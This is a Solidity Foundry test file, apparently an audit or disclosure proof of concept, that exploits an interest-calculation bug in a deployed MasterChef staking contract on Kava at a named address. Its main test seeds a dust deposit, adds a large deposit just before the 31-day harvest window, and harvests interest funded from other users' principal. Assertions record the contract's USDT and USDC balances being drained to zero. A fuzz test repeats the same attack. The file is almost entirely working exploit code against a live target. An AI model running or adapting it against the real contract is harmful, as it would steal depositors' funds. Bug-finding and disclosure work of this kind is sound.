// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IMasterChef {
    function deposit(uint256 pid, uint256 amount) external;
    function withdraw(uint256 pid, uint256 amount) external;
    function emergencyWithdraw(uint256 pid) external;
    function userInfo(uint256 pid, address user) external view returns (
        uint256 amount,
        uint256 rewardDebt,
        uint256 rewardLockedUp,
        uint256 nextHarvestUntil,
        uint256 lastInterestPaidTimestamp
    );
    function poolInfo(uint256 pid) external view returns (
        address lpToken,
        uint256 allocPoint,
        uint256 lastRewardBlock,
        uint256 accTokenPerShare,
        uint256 harvestInterval,
        uint16 depositFeeBP,
        uint16 interestRate
    );
    function pendingToken(uint256 pid, address user) external view returns (uint256);
    function totalLockedUpRewards() external view returns (uint256);
    function owner() external view returns (address);
}

/// @notice Fork PoC for Rising Undead Kava MasterChef (0xc732...) interest-paid-from-principal bug.
/// Deployed runtime is byte-identical to audited MasterChef source (solc 0.6.12 optimizer off;
/// see evidence/equivalence.txt). Run with:
///   forge test --fork-url https://evm.kava-rpc.com --fork-block-number 24152911 -vv
contract RisingUndeadTest is Test {
    address constant CHEF = 0xc732471083342a842a728221878327c8DeE8aEDB;
    address constant USDC = 0xfA9343C3897324496A05fC75abeD6bAC29f8A40f; // pid 0, 6dp, interestRate 6
    address constant USDT = 0xB44a9B6905aF7c801311e8F4E76932ee959c663C; // pid 1, 6dp, interestRate 6
    address constant ATTACKER = address(0xBEEF);

    IMasterChef constant chef = IMasterChef(CHEF);

    uint256 constant HARVEST_INTERVAL = 2678400; // 31 days
    uint256 constant PER_DAY_INTEREST = 16;       // (6 * 1000) / 365

    function setUp() public {}

    function _setTokenBalance(address token, address who, uint256 amount) internal {
        // Both Kava Multichain USDC 0xfA9343 and USDT 0xB44a9B store balances at mapping slot 2.
        bytes32 slot = keccak256(abi.encode(who, uint256(2)));
        vm.store(token, slot, bytes32(amount));
    }

    function test_PoC_principalFundedInterestDrain() public {
        // Pin assertion: deployed runtime code hash matches the audited MasterChef bytecode.
        assertEq(keccak256(CHEF.code), 0x0db547d3d8ebd5ad1a3cacfc149460437a8491ca5fcc9342a0e9055b1eba18f3);

        (, , , , uint256 harvestInterval1, uint16 fee1, uint16 rate1) = chef.poolInfo(1);
        (, , , , uint256 harvestInterval0, uint16 fee0, uint16 rate0) = chef.poolInfo(0);
        assertEq(harvestInterval1, HARVEST_INTERVAL);
        assertEq(harvestInterval0, HARVEST_INTERVAL);
        assertEq(rate1, 6);
        assertEq(rate0, 6);
        assertEq(fee1, 0);
        assertEq(fee0, 0);

        uint256 usdtBefore = IERC20(USDT).balanceOf(CHEF);
        uint256 usdcBefore = IERC20(USDC).balanceOf(CHEF);
        emit log_named_uint("contract_usdt_before", usdtBefore);
        emit log_named_uint("contract_usdc_before", usdcBefore);

        uint256 attackerUsdt0 = 10_000_000_000; // 10,000 USDT (6dp), fork-only storage funding
        uint256 attackerUsdc0 = 1_000_000_000;  // 1,000 USDC (6dp)
        _setTokenBalance(USDT, ATTACKER, attackerUsdt0);
        _setTokenBalance(USDC, ATTACKER, attackerUsdc0);

        vm.startPrank(ATTACKER);
        IERC20(USDT).approve(CHEF, type(uint256).max);
        IERC20(USDC).approve(CHEF, type(uint256).max);

        uint256 t0 = block.timestamp;
        // Plant 1-unit seeds in both pools. This is the only capital locked for 31 days (dust).
        chef.deposit(1, 1);
        chef.deposit(0, 1);

        // Wait until 2 seconds before the 31-day seed harvest window expires.
        vm.warp(t0 + HARVEST_INTERVAL - 2);

        // Large deposits made while the seed's pending interest floors to zero:
        // pending = floor(30 days * 16 * seed1 / 100000) = 0, so payOrLockupPendingToken()
        // does NOT update lastInterestPaidTimestamp (still t0). Then amount increases to seed + A.
        uint256 largeUsdt = 5_846_774_193; // x = largeUsdt + 1 = 5,846,774,194 -> 31d interest = 29,000,000
        uint256 largeUsdc = 181_612_903;   // x = largeUsdc + 1 = 181,612,904 -> 31d interest = 900,800
        chef.deposit(1, largeUsdt);
        chef.deposit(0, largeUsdc);

        (uint256 a1, , , uint256 next1, uint256 last1) = chef.userInfo(1, ATTACKER);
        (uint256 a0, , , uint256 next0, uint256 last0) = chef.userInfo(0, ATTACKER);
        assertEq(a1, largeUsdt + 1);
        assertEq(next1, t0 + HARVEST_INTERVAL);
        assertEq(last1, t0); // stale timestamp survives the large deposit
        assertEq(a0, largeUsdc + 1);
        assertEq(next0, t0 + HARVEST_INTERVAL);
        assertEq(last0, t0);

        // Cross the harvest interval; pending is computed on the full amount over 31 days.
        vm.warp(t0 + HARVEST_INTERVAL + 2);
        chef.deposit(1, 0); // triggers payOrLockupPendingToken -> pays from contract principal
        chef.deposit(0, 0);

        emit log_named_uint("contract_usdt_after_harvest", IERC20(USDT).balanceOf(CHEF));
        emit log_named_uint("contract_usdc_after_harvest", IERC20(USDC).balanceOf(CHEF));
        assertEq(IERC20(USDT).balanceOf(CHEF), a1);
        assertEq(IERC20(USDC).balanceOf(CHEF), a0);

        // Return principal (seed + large deposit); all capital except 1-unit seed was locked only ~4 seconds.
        chef.withdraw(1, a1);
        chef.withdraw(0, a0);
        vm.stopPrank();

        uint256 profitUsdt = IERC20(USDT).balanceOf(ATTACKER) - attackerUsdt0;
        uint256 profitUsdc = IERC20(USDC).balanceOf(ATTACKER) - attackerUsdc0;
        emit log_named_uint("usdt_profit_units", profitUsdt);
        emit log_named_uint("usdc_profit_units", profitUsdc);
        assertEq(profitUsdt, 29_000_000); // 29.000000 USDT stolen from contract balance
        assertEq(profitUsdc, 900_800);    // 0.900800 USDC stolen from contract balance
        assertEq(IERC20(USDT).balanceOf(CHEF), 0);
        assertEq(IERC20(USDC).balanceOf(CHEF), 0);
        assertEq(IERC20(USDT).balanceOf(ATTACKER), attackerUsdt0 + 29_000_000);
        assertEq(IERC20(USDC).balanceOf(ATTACKER), attackerUsdc0 + 900_800);
        emit log_named_uint("usdt_final_attacker", IERC20(USDT).balanceOf(ATTACKER));
        emit log_named_uint("usdc_final_attacker", IERC20(USDC).balanceOf(ATTACKER));
    }

    function testFuzz_principalFundedInterest(uint256 extra) public {
        uint256 initial = 10_000_000_000;
        _setTokenBalance(USDT, ATTACKER, initial);
        uint256 t0 = block.timestamp;
        vm.startPrank(ATTACKER);
        IERC20(USDT).approve(CHEF, type(uint256).max);
        chef.deposit(1, 1);
        vm.warp(t0 + HARVEST_INTERVAL - 2);
        uint256 large = 5_846_774_193 - (extra % 1_000_000_000);
        chef.deposit(1, large);
        (, , , , uint256 last) = chef.userInfo(1, ATTACKER);
        assertEq(last, t0);
        vm.warp(t0 + HARVEST_INTERVAL + 2);
        chef.deposit(1, 0);
        uint256 x = large + 1;
        uint256 expected = (31 * PER_DAY_INTEREST * x) / 1000 / 100;
        chef.withdraw(1, x);
        vm.stopPrank();
        uint256 profit = IERC20(USDT).balanceOf(ATTACKER) - initial;
        assertEq(profit, expected);
        assertGt(profit, 0);
        assertEq(IERC20(USDT).balanceOf(ATTACKER), initial + profit);
    }
}
